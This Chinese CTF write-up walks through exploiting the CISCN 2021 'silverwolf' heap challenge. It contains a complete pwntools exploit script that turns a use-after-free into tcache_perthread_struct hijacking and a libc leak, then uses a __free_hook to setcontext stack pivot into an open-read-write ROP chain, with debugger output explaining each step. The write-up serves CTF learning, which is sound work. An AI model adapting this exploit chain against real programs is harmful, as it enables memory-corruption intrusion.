+++
date = '2026-12-26T18:01:24+08:00'
draft = false
title = '刷题小记1'
tags = ["ORW","heap","ciscn","uaf","double free","glibc"]
categories = ["CTF"]
summary = ""
series = ["刷题小记"]
series_order = 1

+++

过几天就要国赛了，赶紧刷点堆方向的题，防止被零封了。刷了四天，收获还是非常大的。题目只有三道，没办法时间太紧了，临近期末周。急匆匆地，后面可能会对文章中涉及到的技巧做些补充

## [[CISCN 2021 初赛]silverwolf](https://www.nssctf.cn/problem/912)

### 基本信息

- 64 位 PIE ELF，Full RELRO、Canary、NX、FORTIFY 都有

```c
Arch:       amd64-64-little
RELRO:      Full RELRO
Stack:      Canary found
NX:         NX enabled
PIE:        PIE enabled
FORTIFY:    Enabled
```
    
- 程序只有**一个槽位**：`Index` 只能填 0，全局变量保存一个 `size` 和一个 `ptr`
    
- `allocate(size)`：`malloc(size)`，`size <= 0x78`

```c
unsigned __int64 allocate()
{
  size_t size_1; // rbx
  void *buf; // rax
  size_t size; // [rsp+0h] [rbp-18h] BYREF
  unsigned __int64 v4; // [rsp+8h] [rbp-10h]

  v4 = __readfsqword(0x28u);
  __printf_chk(1LL, "Index: ");
  __isoc99_scanf(&unk_1144, &size);
  if ( !size )
  {
    __printf_chk(1LL, "Size: ");
    __isoc99_scanf(&unk_1144, &size);
    size_1 = size;
    if ( size > 0x78 )
    {
      __printf_chk(1LL, "Too large");
    }
    else
    {
      buf = malloc(size);
      if ( buf )
      {
        ::size = size_1;
        buf = buf;           // 左边的是全局变量，右边的是局部变量
        puts("Done!");
      }
      else
      {
        puts("allocate failed");
      }
    }
  }
  return __readfsqword(0x28u) ^ v4;
}
```

- `delete()`：`free(ptr)`，**free 后没有把 ptr 清零**

```c
unsigned __int64 delete()
{
  __int64 v1; // [rsp+0h] [rbp-18h] BYREF
  unsigned __int64 v2; // [rsp+8h] [rbp-10h]

  v2 = __readfsqword(0x28u);
  __printf_chk(1LL, "Index: ");
  __isoc99_scanf(&unk_1144, &v1);
  if ( !v1 && buf )
    free(buf);
  return __readfsqword(0x28u) ^ v2;
}
```

- `show()`：`printf("Content: %s\n", ptr)`，打印 ptr 指向的内存

```c
unsigned __int64 show()
{
  __int64 v1; // [rsp+0h] [rbp-18h] BYREF
  unsigned __int64 v2; // [rsp+8h] [rbp-10h]

  v2 = __readfsqword(0x28u);
  __printf_chk(1LL, "Index: ");
  __isoc99_scanf(&unk_1144, &v1);
  if ( !v1 && buf )
    __printf_chk(1LL, "Content: %s\n", (const char *)buf);
  return __readfsqword(0x28u) ^ v2;
}
```

- `edit(data)`：从 ptr 开始逐字节读，遇到换行把它改成 `\0`，最多写保存的 `size` 字节

```c
unsigned __int64 edit()
{
  _BYTE *buf; // rbx
  char *v1; // rbp
  __int64 v3; // [rsp+0h] [rbp-28h] BYREF
  unsigned __int64 v4; // [rsp+8h] [rbp-20h]

  v4 = __readfsqword(0x28u);
  __printf_chk(1LL, "Index: ");
  __isoc99_scanf(&unk_1144, &v3);
  if ( !v3 )
  {
    if ( buf )
    {
      __printf_chk(1LL, "Content: ");
      buf = buf;
      if ( size )
      {
        v1 = (char *)buf + size;
        while ( 1 )
        {
          read(0, buf, 1uLL);
          if ( *buf == 10 )
            break;
          if ( ++buf == v1 )
            return __readfsqword(0x28u) ^ v4;
        }
        *buf = 0;
      }
    }
  }
  return __readfsqword(0x28u) ^ v4;
}
```

- `init()` 用 seccomp 只允许 syscall 0、1、2，也就是 `read`、`write`、`open`；其它 syscall 被 kill。`system("/bin/sh")` 最终要 `execve`，走不通

```c
 line  CODE  JT   JF      K
=================================
 0000: 0x20 0x00 0x00 0x00000004  A = arch
 0001: 0x15 0x00 0x07 0xc000003e  if (A != ARCH_X86_64) goto 0009
 0002: 0x20 0x00 0x00 0x00000000  A = sys_number
 0003: 0x35 0x00 0x01 0x40000000  if (A < 0x40000000) goto 0005
 0004: 0x15 0x00 0x04 0xffffffff  if (A != 0xffffffff) goto 0009
 0005: 0x15 0x02 0x00 0x00000000  if (A == read) goto 0008
 0006: 0x15 0x01 0x00 0x00000001  if (A == write) goto 0008
 0007: 0x15 0x00 0x01 0x00000002  if (A != open) goto 0009
 0008: 0x06 0x00 0x00 0x7fff0000  return ALLOW
 0009: 0x06 0x00 0x00 0x00000000  return KILL
```

所以漏洞是 **UAF（释放后使用）**：`free()` 之后 `ptr` 仍然指着那块已释放的内存，`show()` 能读它、`edit()` 能改它。本题就是围绕这个 UAF 打 glibc 2.27 的 tcache

### 利用思路

>所以大体思路是：**UAF 改 tcache 链头拿到 `tcache_perthread_struct` → 伪造 0x250 bin 已满 → free 进 unsorted bin 泄 libc → 改 entries 做任意地址分配 → `__free_hook = setcontext+53` → 栈迁到堆上 → ORW 读 `./flag`**

1. `add(0x78) → free() → show()` 泄一个堆指针，这是 tcache 链上的下一个节点
    
2. UAF 把 tcache 的 next 改成 `heap_base + 0x10`，两次 `add(0x78)` 后拿到 tcache 管理块
    
3. 把管理块里“0x250 bin”的 count 改成 7；再 `free()` 它时 tcache 认为 bin 满，把它放进 unsorted bin，泄出 `main_arena` 得到 libc
    
4. 把 tcache 的 `entries[]` 全改成我们想要的地址；之后不同大小的 `add()` 会返回 `__free_hook`、路径区、ORW 区、伪 ucontext 区
    
5. 写 `__free_hook = setcontext+53`，写 ORW，写好 ucontext 的 `rsp` 和返回地址，最后 `free()` 触发
    
### EXP

```python
from pwn import *
context(arch = 'amd64',os = 'linux')
#io = process("./silverwolf_patched")
io = remote('node4.anna.nssnode.cn',29628)
elf = ELF('./silverwolf_patched')
libc = ELF('./libc-2.27.so')
def choice(idx):
    io.recvuntil(b'choice: ')
    io.sendline(str(idx).encode())

def add(size):
    choice(1)
    io.sendlineafter(b'Index: ', b'0')
    io.sendlineafter(b'Size: ', str(size).encode())

def edit(content):
    choice(2)
    io.sendlineafter(b'Index: ', b'0')
    io.sendlineafter(b'Content: ',content)

def free():
    choice(4)
    io.sendlineafter(b'Index: ', str(0).encode())

def show():
    choice(3)
    io.sendlineafter(b'Index: ', b'0')

# =============== leak heap base ================
#attach(io)
#pause()
add(0x78)
free()
show()

io.recvuntil(b'Content: ')
heap_base = u64(io.recv(6).ljust(8, b'\x00')) - 0x11b0
success(f'Heap base address:{hex(heap_base)}')

# =============== leak libc base ================
# 劫持 tcache_perthread_struct
edit(p64(heap_base + 0x10))
add(0x78)
add(0x78)
# size = 0x20 + 35 * 0x10 = 0x20 + 0x230 = 0x250
# counts[0x250] = 7 满了
# 这样释放 tcache_perthread_struct 时直接进入unsorted bin
edit(p64(0) * 4 + p64(0x0000000007000000))

free() # free unsorted bin
show()
io.recvuntil(b'Content: ')
libc_base = u64(io.recvn(6) + b'\x00\x00') - (0x70 + libc.sym['__malloc_hook'])
success(f'Libc base addr:{hex(libc_base)}')

# =============== ORW ================
free_hook = libc_base + libc.sym['__free_hook']
pop_rdi = libc_base + 0x215BF
pop_rax = libc_base + 0x43AE8
pop_rsi = libc_base + 0x23EEA
pop_rdx = libc_base + 0x1B96
open = libc_base + libc.sym['open']
read = libc_base + libc.sym['read']
write = libc_base + libc.sym['write']
setcontext = libc_base + libc.sym['setcontext'] + 53
syscall = libc_base + 0xE5965
flag_addr = heap_base + 0x1000
ret = libc_base + 0x8AA

orw1 = heap_base + 0x3000
orw2 = heap_base + 0x3060

stack_pivot_1 = heap_base + 0x2000
stack_pivot_2 = heap_base + 0x20A0

payload = b'\x00' * 0x40      # 64 个 counts 都置0
payload += p64(free_hook)     # 0x20 的头指针
payload += p64(0)             # 0x30 的头指针
payload += p64(flag_addr)     # 0x40 的头指针
payload += p64(stack_pivot_1) # 0x50 的头指针
payload += p64(stack_pivot_2) # 0x60 的头指针
payload += p64(orw1)          # 0x70 的头指针
payload += p64(orw2)          # 0x80 的头指针

edit(payload)

orw = p64(pop_rdi) + p64(flag_addr)
orw += p64(pop_rax) + p64(2)
orw += p64(pop_rsi) + p64(0)
orw += p64(pop_rdx) + p64(0)
orw += p64(syscall)                 # open(*flag_addr,0,0) <=> open('./flag',0,0)

orw += p64(pop_rdi) + p64(3)
orw += p64(pop_rsi) + p64(orw1)
orw += p64(pop_rdx) + p64(0x30)
orw += p64(read)                    # read(3,orw1,0x30)

orw += p64(pop_rdi) + p64(1)
orw += p64(pop_rsi) + p64(orw1)
orw += p64(pop_rdx) + p64(0x30)
orw += p64(write)                   # write(1,orw1,0x30)

add(0x18)             # 调用 __free_hook

edit(p64(setcontext)) # 劫持 __free_hook 至 setcontext

add(0x38)
edit(b'./flag')       # 往 flag_addr 写入 './flag'，用于open函数

# orw1
add(0x68)
edit(orw[:0x60])

# orw2
add(0x78)
edit(orw[0x60:])

# stack_pivot_2
add(0x58)
edit(p64(orw1) + p64(ret))

# stack_pivot_1
add(0x48)

# 触发ROP
free()

io.interactive()
```

### 关键步骤复盘

#### 第一步：泄 heap base

```python
add(0x78)  
free()  
show()  

io.recvuntil(b'Content: ')  
heap_base = u64(io.recv(6).ljust(8, b'\x00')) - 0x11b0  
success(f'Heap base address:{hex(heap_base)}')
```

- `add(0x78)` 拿到一个 `chunk`。请求 0x78 在 64 位下实际得到 **chunk size 0x80** 的块，对应 tcache 的 `0x80` bin
    
- 关键点：程序在进菜单前调用过 `seccomp_init` / `seccomp_rule_add`，里面已经做过 `malloc/free`，所以这个 tcache bin不是空的。`free()` 把刚拿到的块插回链表头部时，会写 `e->next = tcache->entries[idx]`，也就是指向原来已经在链表里的另一个块

```c
pwndbg> bins
tcachebins
0x20 [  7]:  0x555555a02610 —▸ 0x555555a02790 —▸ 0x555555a025f0 —▸ 0x555555a028a0 —▸ 0x555555a020b0 —▸ 0x555555a02450 —▸ 0x555555a02020 ◂— 0
0x70 [  7]:  0x555555a02360 —▸ 0x555555a020d0 —▸ 0x555555a022f0 —▸ 0x555555a02490 —▸ 0x555555a02630 —▸ 0x555555a027b0 —▸ 0x555555a02040 ◂— 0
0x80 [  7]:  0x555555a01e90 —▸ 0x555555a021b0 —▸ 0x555555a02250 —▸ 0x555555a023d0 —▸ 0x555555a02570 —▸ 0x555555a02820 —▸ 0x555555a01fa0 ◂— 0
0xd0 [  3]:  0x555555a01ad0 —▸ 0x555555a017a0 —▸ 0x555555a01310 ◂— 0
0xf0 [  2]:  0x555555a026a0 —▸ 0x555555a01cd0 ◂— 0
fastbins
0x20:        0x555555a01f00 —▸ 0x555555a02220 —▸ 0x555555a022c0 —▸ 0x555555a02460 ◂— 0
0x70:        0x555555a01e10 —▸ 0x555555a01f20 —▸ 0x555555a02130 —▸ 0x555555a024f0 ◂— 0
unsortedbin
empty
smallbins
empty
largebins
empty
```

- `show()` 对已释放的 ptr 调用 `printf("%s", ptr)`，它会从用户数据开头一直输出到第一个空字节。于是前 8 个字节的 `next` 被当成字符串打出来

```c
pwndbg> x/30gx 0x555555a01e80
0x555555a01e80: 0x0000000000000000      0x0000000000000081
0x555555a01e90: 0x0000555555a021b0      0x0000555555a01010
0x555555a01ea0: 0x0000000000000000      0x0000000000000000
0x555555a01eb0: 0x0000000000000000      0x0000000000000000
0x555555a01ec0: 0x0000000000000001      0x0000000000000000
0x555555a01ed0: 0x0000000000000000      0x0000000000000000
0x555555a01ee0: 0x0000000000000000      0x0000000000000000
0x555555a01ef0: 0x0000000000000000      0x0000000000000000
0x555555a01f00: 0x0000000000000000      0x0000000000000021
0x555555a01f10: 0x0000555555a02220      0x0000000000000000
0x555555a01f20: 0x0000000000000001      0x0000000000000071
0x555555a01f30: 0x0000555555a02130      0x0000000200000001
0x555555a01f40: 0xffffffffffffffff      0xffffffffffffffff
0x555555a01f50: 0x0000000100000000      0x0000000000000000
0x555555a01f60: 0x0000000035094117      0x0000000000000000
```

泄露的数据是 `0x555555a021b0`，再结合基址算出来偏移是 `0x11b0`

```c
pwndbg> vmmap heap
LEGEND: STACK | HEAP | CODE | DATA | WX | RODATA
               Start                End Perm     Size  Offset File (set vmmap-prefer-relpaths on)
      0x555555a00000     0x555555a01000 rw-p     1000  400000 silverwolf_patched
►     0x555555a01000     0x555555a22000 rw-p    21000       0 [heap]
      0x7ffff79e2000     0x7ffff7bc9000 r-xp   1e7000       0 libc-2.27.so
pwndbg> p/x 0x0000555555a021b0-0x555555a01000
$1 = 0x11b0
```

#### 第二步：劫持 tcache 管理块

```python
edit(p64(heap_base + 0x10))  
add(0x78)  
add(0x78)  
​  
# counts[0x250] = 7 满了  
edit(p64(0) * 4 + p64(0x0000000007000000))
```

- `tcache_perthread_struct` 是 glibc 每个线程用来管理 tcache 的结构。2.27 里它在堆的开头，chunk 从 `heap_base` 开始，用户数据从 **`heap_base + 0x10`** 开始。结构大致是：
    
```c
heap_base + 0x10:  
    char counts[64];              // 64 个大小bin的计数，每个 1 字节  
    tcache_entry *entries[64];    // 每个bin的链表头指针
```

- 当前还没有其它 `add`，全局 ptr 仍指向刚才那个已释放的 0x80 chunk。`edit(p64(heap_base + 0x10))` 就是改它的 `next`，让链表的下一个节点变成 tcache 管理块
    
- 第一次 `add(0x78)` 拿回原来的 `chunk`，此时 `tcache->entries[0x80]` 已经变成我们写的 `heap_base + 0x10`。第二次 `add(0x78)` 就真的把这个 `tcache` 管理块当普通 `chunk` 返回了。现在全局 ptr 指向 `heap_base + 0x10`，**并且程序保存的 `size` 是 `0x78`**，所以接下来可以往管理块里写 0x78 字节

- `tcachebin` 按 `chunk size` 分档：从 `0x20` 开始，每档增加 `0x10`.`tcache` 管理块自己的大小是 **0x250**，它的索引是：
    
```c
idx = (0x250 - 0x20) / 0x10 = 0x23 = 35
```

- 所以 `counts[35]` 是 `0x250 bin` 的计数器。脚本的 `p64(0) * 4 + p64(0x0000000007000000)` 展开到内存是：
    
    - 前 4 个 qword，共 32 字节，把 `counts[0..31]` 清零；
        
    - 第 5 个 qword 从 `counts[32]` 开始，小端字节为 `00 00 00 07 00 00 00 00`，正好把 `counts[35]` 写成 **7**
        
- **为什么是 7**：tcache 每档最多放 7 个。`free` 时如果 `count < 7` 才放进 tcache；这里写 7 就是骗它“满了”。0x250 又大于 fastbin 的最大 0x80 大小，所以接下来 free 这个块不会被 tcache/fastbin 接收，只能进 **unsorted bin**

#### 第三步：free 进 unsorted，泄 libc

```python
free() # free unsorted bin  
show()  
io.recvuntil(b'Content: ')  
libc_base = u64(io.recvn(6) + b'\x00\x00') - (0x70 + libc.sym['__malloc_hook'])
```

- 此时 `free()` 释放的是 `tcache` 管理块。因为 `counts[35] == 7`，它绕过 tcache 进入 unsorted bin。空 unsorted bin 的 `fd`、`bk` 都指向 `main_arena + 96`（写成偏移就是 `main_arena + 0x60`），这个值被写进管理块用户区前 8 字节，正落在原来的 `counts` 上
    
- `show()` 读这块已释放内存，前 `6` 字节就是 `main_arena + 0x60`。脚本用 `recvn(6)` 一次收满 6 字节再加两个零字节得到完整地址
    
- `__malloc_hook` 在这份 libc 的偏移是 `0x3ebc30`，`main_arena` 就在它附近；`__malloc_hook + 0x70 = 0x3ebca0 = main_arena + 0x60`。所以用 `libc.sym['__malloc_hook']` 当锚点，减去 `0x70 + __malloc_hook_offset`，就得到 libc 基址
    
- 这一步以后原来的 tcache counts/entries 已经被 `fd/bk` 覆盖了，但没关系：全局 ptr 仍是指向管理块的悬空指针，后面的 `edit(payload)` 还会重新覆盖整个管理块

#### 第四步：准备地址和 gadget
```python
free_hook = libc_base + libc.sym['__free_hook']  
pop_rdi = libc_base + 0x215BF  
pop_rax = libc_base + 0x43AE8  
pop_rsi = libc_base + 0x23EEA  
pop_rdx = libc_base + 0x1B96   
read = libc_base + libc.sym['read']  
write = libc_base + libc.sym['write']  
setcontext = libc_base + libc.sym['setcontext'] + 53  
syscall = libc_base + 0xE5965  
flag_addr = heap_base + 0x1000  
ret = libc_base + 0x8AA  
orw1 = heap_base + 0x3000  
orw2 = heap_base + 0x3060  
stack_pivot_1 = heap_base + 0x2000  
stack_pivot_2 = heap_base + 0x20A0
```

- `__free_hook` 是被 `free()` 检查的函数指针，偏移 `0x3ed8e8`
    
- `flag_addr = heap_base + 0x1000` 是准备放 `./flag` 路径字符串的堆地址；`orw1 = heap_base + 0x3000` 放 ROP 链，`orw2 = orw1 + 0x60` 接着放；`stack_pivot_1 = heap_base + 0x2000` 是伪 `ucontext_t` 起点，`stack_pivot_2 = stack_pivot_1 + 0xA0` 正好是它的 `rsp` 字段。它们都是初始堆里已映射、可读写的区域，后面靠 tcache entries 让 `malloc` 直接返回这些地址，不需要真的连续分配。
    
- `ret = libc_base + 0x8AA` 是一条单独的 `ret`，专门用于 setcontext 的栈对齐，下面专题会讲。
    
#### 第五步：重写 tcache entries，把 malloc 变成任意地址分配

```python
payload = b'\x00' * 0x40      # 64 个 counts 都置0  
payload += p64(free_hook)     # 0x20 的头指针  
payload += p64(0)             # 0x30 的头指针  
payload += p64(flag_addr)     # 0x40 的头指针  
payload += p64(stack_pivot_1) # 0x50 的头指针  
payload += p64(stack_pivot_2) # 0x60 的头指针  
payload += p64(orw1)          # 0x70 的头指针  
payload += p64(orw2)          # 0x80 的头指针  
​  
edit(payload)
```

- `counts[64]` 占 0x40 字节，紧接着就是 `entries[64]`，每项 8 字节。这里把 counts 全清零，然后依次写 `entries[0]` 到 `entries[6]`
    
- `malloc(0x78)` 被返回时会走 `tcache`，检查的是 `tcache->entries[idx] != NULL`，**不是 count > 0**；所以 `counts` 全是 `0` 也能拿 `entries` 里的指针。`tcache_get` 随后会做 `--count`（2.27 这里是有符号 `char`，0 减成 -1），但它不拿这个值做判断，所以完全不影响本次分配。这就是 `entries` 能当“任意分配清单”的原因
    
请求大小和 tcache bin、脚本用途的对应关系：

|`ADD()` 的请求|实际 `chunk` 大小|tcache_idx|entrise 指向|用途|
|---|---|---|---|---|
|0x18|0x20|0|`__free_hook`|写 hook|
|0x38|0x40|2|`flag_addr`|写 `./flag`|
|0x48|0x50|3|`stack_pivot_1`|伪 ucontext 起点；最后 free 它|
|0x58|0x60|4|`stack_pivot_2`|写 `[ctx+0xa0]`、`[ctx+0xa8]`|
|0x68|0x70|5|`orw1`|写 ROP 前半段|
|0x78|0x80|6|`orw2`|写 ROP 后半段|

（bin 0x30 的 entries[1] 是 0，脚本没用到它）

- 之后每次 `edit` 写得下的长度由那次 `add(size)` 保存的 size 决定，这也解释了脚本后面为什么按 0x68 写前 0x60、按 0x78 写后半段、按 0x58 写 16 字节的 ucontext 字段
    
#### 第六步：构造 ORW ROP
```python
orw = p64(pop_rdi) + p64(flag_addr)  
orw += p64(pop_rax) + p64(2)  
orw += p64(pop_rsi) + p64(0)  
orw += p64(pop_rdx) + p64(0)  
orw += p64(syscall)                 # open(*flag_addr,0,0) <=> open('./flag',0,0)  
  
orw += p64(pop_rdi) + p64(3)  
orw += p64(pop_rsi) + p64(orw1)  
orw += p64(pop_rdx) + p64(0x30)  
orw += p64(read)                    # read(3,orw1,0x30)  
  
orw += p64(pop_rdi) + p64(1)  
orw += p64(pop_rsi) + p64(orw1)  
orw += p64(pop_rdx) + p64(0x30)  
orw += p64(write)                   # write(1,orw1,0x30)
```

按 ROP 栈上的顺序，它分成三段：

1. **open（9 个 qword）**：`rax=2` 是 syscall 号，`rdi=flag_addr` 指向后面写好的 `./flag\0`，`rsi=0` 是 O_RDONLY，`rdx=0` 是权限位（不使用 O_CREAT 时会被忽略），然后执行 `syscall; ret`。返回值 fd 在 rax 里；进程只有 0、1、2 三个 fd，所以新打开的是 **3**，之所以用 syscall 而不直接用基址加偏移的 open 是因为 seccomp 只允许裸 syscall 2；libc 的 `open()` 封装在 2.27 里内部走的是 `openat`（syscall 257），会被沙箱杀掉。所以真正 open 时用 `pop_rax=2; syscall`

2. **read（7 个 qword）**：`rdi=3`，`rsi=orw1` 要读到哪里，`rdx=0x30` 读多少，然后调用 libc 的 `read`（内部是 syscall 0，允许）。这里故意把 flag 读回 `orw1`，也就是 ROP 链开头：执行到 read 时，`rsp` 已经走到链的后面（第 16 个 qword 之后），前 6 个 qword 已经被消耗；读 0x30 字节刚好覆盖已执行过的开头，**不会破坏后面还没执行的 `pop rdi;1 ... write`**
    
3. **write（7 个 qword）**：`rdi=1` 标准输出，`rsi=orw1` 是刚读进来的 flag，`rdx=0x30`，调用 libc `write`（syscall 1，允许）
    

整条链 23 个 qword，共 **0xB8 字节**

#### 第七步：用任意分配把 payload 放到目标位置

```python
add(0x18)             # 拿到 entries[0] = __free_hook  
edit(p64(setcontext)) # 写 __free_hook = setcontext+53  
  
add(0x38)             # 拿到 entries[2] = flag_addr  
edit(b'./flag')       # 写路径字符串（edit 的换行会补成 '\0'）  
  
add(0x68)             # 拿到 entries[5] = orw1  
edit(orw[:0x60])      # 写 ROP 前 0x60 字节  
  
add(0x78)             # 拿到 entries[6] = orw2 = orw1 + 0x60  
edit(orw[0x60:])      # 写剩下 0x58 字节，两块拼成连续 0xB8 字节  
  
add(0x58)             # 拿到 entries[4] = stack_pivot_2 = stack_pivot_1+0xa0  
edit(p64(orw1) + p64(ret))  # [ctx+0xa0]=新rsp；[ctx+0xa8]=ret 跳板  
  
add(0x48)             # 拿到 entries[3] = stack_pivot_1，不 edit
```

- `add(0x18)` 这条注释说“调用 __free_hook”其实只是通俗说法：这一步是 malloc 返回 `__free_hook` 的地址，后面 `edit(p64(setcontext))` 才把 hook 写成 `libc_base + setcontext + 53`。真正的触发在最后 `free()`。
    
- `orw1` 和 `orw2` 相差 0x60，第一次写的前 0x60 字节和第二次写从偏移 0x60 开始的内容正好接上；第一次末尾的换行 NUL 会被第二次写入覆盖。第二次 `add(0x78)` 时 `tcache_get` 会先读 `orw2` 的首 8 字节当 next，这里恰好是 0，之后清 key 写 `orw2+8`，随后 edit 又把 ROP 后半段完整覆盖上去。
    
- `stack_pivot_2 = stack_pivot_1 + 0xA0`。所以 `edit(p64(orw1) + p64(ret))` 是在写伪 `ucontext_t` 的两个字段：`ctx+0xa0 = orw1`、`ctx+0xa8 = ret`。
    
- 最后的 `add(0x48)` 让 `malloc(0x48)` 返回 `stack_pivot_1`，程序把全局 ptr 更新为它；脚本不 edit，直接留着下面 free。
    

#### 最后：触发 setcontext，开始走 ORW
```python
free()  
```

此时 `free()` 的 ptr 是 `stack_pivot_1`

所以 `__free_hook = setcontext+53` 时，实际执行 `setcontext+53(mem=stack_pivot_1)`。`rdi` 是 `stack_pivot_1`，接下来就是栈迁移

- 关键分配映射和 setcontext 两个字段就是脚本里最值得记的两张表：

```c
add 0x18 → entries[0] = __free_hook  → edit(setcontext+53)  
add 0x38 → entries[2] = heap+0x1000  → edit('./flag')  
add 0x68 → entries[5] = heap+0x3000  → edit(orw[:0x60])  
add 0x78 → entries[6] = heap+0x3060  → edit(orw[0x60:])  
add 0x58 → entries[4] = heap+0x20a0  → edit(p64(orw1)+p64(ret))  
add 0x48 → entries[3] = heap+0x2000  → 最后 free 它

[ctx+0xa0] = orw1       → setcontext 读成 rsp  
[ctx+0xa8] = ret        → 被 push 后当跳板，补偿 push 的 8 字节
```

### 补充：setcontext 怎么用

#### 作用

`ucontext_t` 是 POSIX 保存/恢复执行上下文的结构，`getcontext` 把寄存器、栈指针等保存进去，`setcontext(&ctx)` 再恢复。glibc 的 x86-64 实现里，`setcontext` 会从 `rdi` 指向的结构读出一批寄存器值，其中就包括 `rsp`。所以如果我们能：

1. 控制 `rdi` 指向一块我们写过的内存；
    
2. 把那块内存的 `+0xa0` 写成新的栈地址；
    
那么一次 `setcontext` 就能把栈搬到任意地址，之后 `ret` 就会从新栈上取 ROP 地址。这叫**栈迁移 / stack pivot**。

#### 为什么写 `setcontext + 53`

脚本里：

```python
setcontext = libc_base + libc.sym['setcontext'] + 53  
free_hook = libc_base + libc.sym['__free_hook']
```

对这份 libc（`setcontext` 偏移 0x52180），`setcontext + 53 = 0x521b5`。直接用 objdump 看到的指令是：

```c
pwndbg> disas *&setcontext
Dump of assembler code for function setcontext:
   0x00007ffff7a34180 <+0>:     push   rdi
   0x00007ffff7a34181 <+1>:     lea    rsi,[rdi+0x128]
   0x00007ffff7a34188 <+8>:     xor    edx,edx
   0x00007ffff7a3418a <+10>:    mov    edi,0x2
   0x00007ffff7a3418f <+15>:    mov    r10d,0x8
   0x00007ffff7a34195 <+21>:    mov    eax,0xe
   0x00007ffff7a3419a <+26>:    syscall
   0x00007ffff7a3419c <+28>:    pop    rdi
   0x00007ffff7a3419d <+29>:    cmp    rax,0xfffffffffffff001
   0x00007ffff7a341a3 <+35>:    jae    0x7ffff7a34200 <setcontext+128>
   0x00007ffff7a341a5 <+37>:    mov    rcx,QWORD PTR [rdi+0xe0]
   0x00007ffff7a341ac <+44>:    fldenv [rcx]
   0x00007ffff7a341ae <+46>:    ldmxcsr DWORD PTR [rdi+0x1c0]
   0x00007ffff7a341b5 <+53>:    mov    rsp,QWORD PTR [rdi+0xa0]             // 新栈指针
   0x00007ffff7a341bc <+60>:    mov    rbx,QWORD PTR [rdi+0x80]             // 
   0x00007ffff7a341c3 <+67>:    mov    rbp,QWORD PTR [rdi+0x78]             //
   0x00007ffff7a341c7 <+71>:    mov    r12,QWORD PTR [rdi+0x48]             // 
   0x00007ffff7a341cb <+75>:    mov    r13,QWORD PTR [rdi+0x50]             //
   0x00007ffff7a341cf <+79>:    mov    r14,QWORD PTR [rdi+0x58]             //
   0x00007ffff7a341d3 <+83>:    mov    r15,QWORD PTR [rdi+0x60]             //
   0x00007ffff7a341d7 <+87>:    mov    rcx,QWORD PTR [rdi+0xa8]             // 关注注释这部分
   0x00007ffff7a341de <+94>:    push   rcx                                  //
   0x00007ffff7a341df <+95>:    mov    rsi,QWORD PTR [rdi+0x70]             //
   0x00007ffff7a341e3 <+99>:    mov    rdx,QWORD PTR [rdi+0x88]             //
   0x00007ffff7a341ea <+106>:   mov    rcx,QWORD PTR [rdi+0x98]             //
   0x00007ffff7a341f1 <+113>:   mov    r8,QWORD PTR [rdi+0x28]              //
   0x00007ffff7a341f5 <+117>:   mov    r9,QWORD PTR [rdi+0x30]              //
   0x00007ffff7a341f9 <+121>:   mov    rdi,QWORD PTR [rdi+0x68]             //
   0x00007ffff7a341fd <+125>:   xor    eax,eax                              //
   0x00007ffff7a341ff <+127>:   ret                                         // 
   0x00007ffff7a34200 <+128>:   mov    rcx,QWORD PTR [rip+0x398c61]        # 0x7ffff7dcce68
   0x00007ffff7a34207 <+135>:   neg    eax
   0x00007ffff7a34209 <+137>:   mov    DWORD PTR fs:[rcx],eax
   0x00007ffff7a3420c <+140>:   or     rax,0xffffffffffffffff
   0x00007ffff7a34210 <+144>:   ret
```

正常情况下 `setcontext` 开头还有保存信号栈/恢复 sigmask 之类的现场工作，而且它是一个普通函数调用，返回地址已经在原栈上。我们是从 `__free_hook` 直接跳到中途，不需要它开头的逻辑；**+53 正好跳过函数开头的 `push rdi` 等指令**，从 `mov rsp,[rdi+0xa0]` 开始，直接把受控的 ctx 当寄存器源。`+53` 只适用于这份 2.27 的 `setcontext` 布局，换 libc 版本要重新看汇编

#### 脚本里的伪 `ucontext_t` 长什么样

令 `ctx = stack_pivot_1 = heap_base + 0x2000`。脚本只在两个位置写了有意义的值：

```c
ctx + 0x000 ：其它字段基本没初始化（反正是从堆上读）  
ctx + 0x0a0 ：orw1        ← 对应 setcontext 的 "新 rsp"  
ctx + 0x0a8 ：ret         ← 对应 "push 到新栈上的返回地址"
```

`ctx + 0xa0` 正好等于 `stack_pivot_2 = stack_pivot_1 + 0xA0 = heap_base + 0x20A0`。脚本在 `add(0x58)` 拿到 `stack_pivot_2` 后写入：

```python
edit(p64(orw1) + p64(ret))
```

所以：

- `mov rsp, [rdi+0xa0]` 执行后，`rsp = orw1 = heap_base + 0x3000`；
    
- `mov rcx, [rdi+0xa8]` 得到 `rcx = ret = libc + 0x8AA`；
    
- `push rcx` 会先把 `rsp` 减 8，把 `ret` 写到 `orw1 - 8`；
    
- 最后 `ret` 弹出 `ret` gadget，进入 `ret`，它再从当前位置 `orw1` 弹出第一个 ROP qword。
    

执行流可以画成：

```c
__free_hook(mem=ctx)  
  → setcontext+0x35：rsp = [ctx+0xa0] = orw1  
  → rcx = [ctx+0xa8] = ret  
  → push rcx：把 ret 写到 orw1-8  
  → ...恢复其它寄存器...  
  → setcontext 的 ret → 跳到 ret gadget → 再 ret  
        → 弹出 [orw1] = pop_rdi，rsp = orw1+8  
        → pop rdi 弹出 [orw1+8] = flag_addr  
        → ...开始 ORW 链
```

#### 为什么 `[ctx+0xa8]` 必须写 `ret`，不能直接写 `pop_rdi`

因为 `push rcx` 已经把新栈指针压低了 8 字节。如果不放一个单独的 `ret` 做跳板，setcontext 最后的 `ret` 会直接跳到 `pop_rdi`，但此时 `rsp` 还指着 `orw1` 的第一个 qword（也就是 `pop_rdi` 本身的地址）；`pop rdi` 会把 `orw1` 处的 `pop_rdi` 地址当作参数弹进 `rdi`，整个链就错位了。

脚本写：

```python
ctx+0xa8 = ret          # 单独的 ret gadget  
orw1+0x00 = pop_rdi  
orw1+0x08 = flag_addr
```

则 setcontext 尾部 `ret` 先落到中间那个 `ret`；它再弹一次，把 `pop_rdi` 当返回地址、`rsp` 正好到 `flag_addr`，链就从正确位置开始。**这个多余的 `ret` 是在补偿 `push rcx` 造成的 8 字节栈偏移**

#### 为什么其它寄存器没写也不会炸

`setcontext+53` 后面的确还会从 `ctx` 读 `rbx、rbp、r12~r15、rsi、rdx、rcx、r8、r9、rdi`，这块堆的其它字节是没初始化的。但我们的 ROP 一开始就按顺序用 `pop rdi`、`pop rax`、`pop rsi`、`pop rdx` 把要用的寄存器覆盖成确定值，随后只调 syscall 和 libc 的 read/write；而这些路径不依赖那几个未初始化的 callee-saved 寄存器。所以脚本只需精确填 `ctx+0xa0`、`ctx+0xa8` 两个字段，其余不用构造完整 struct。

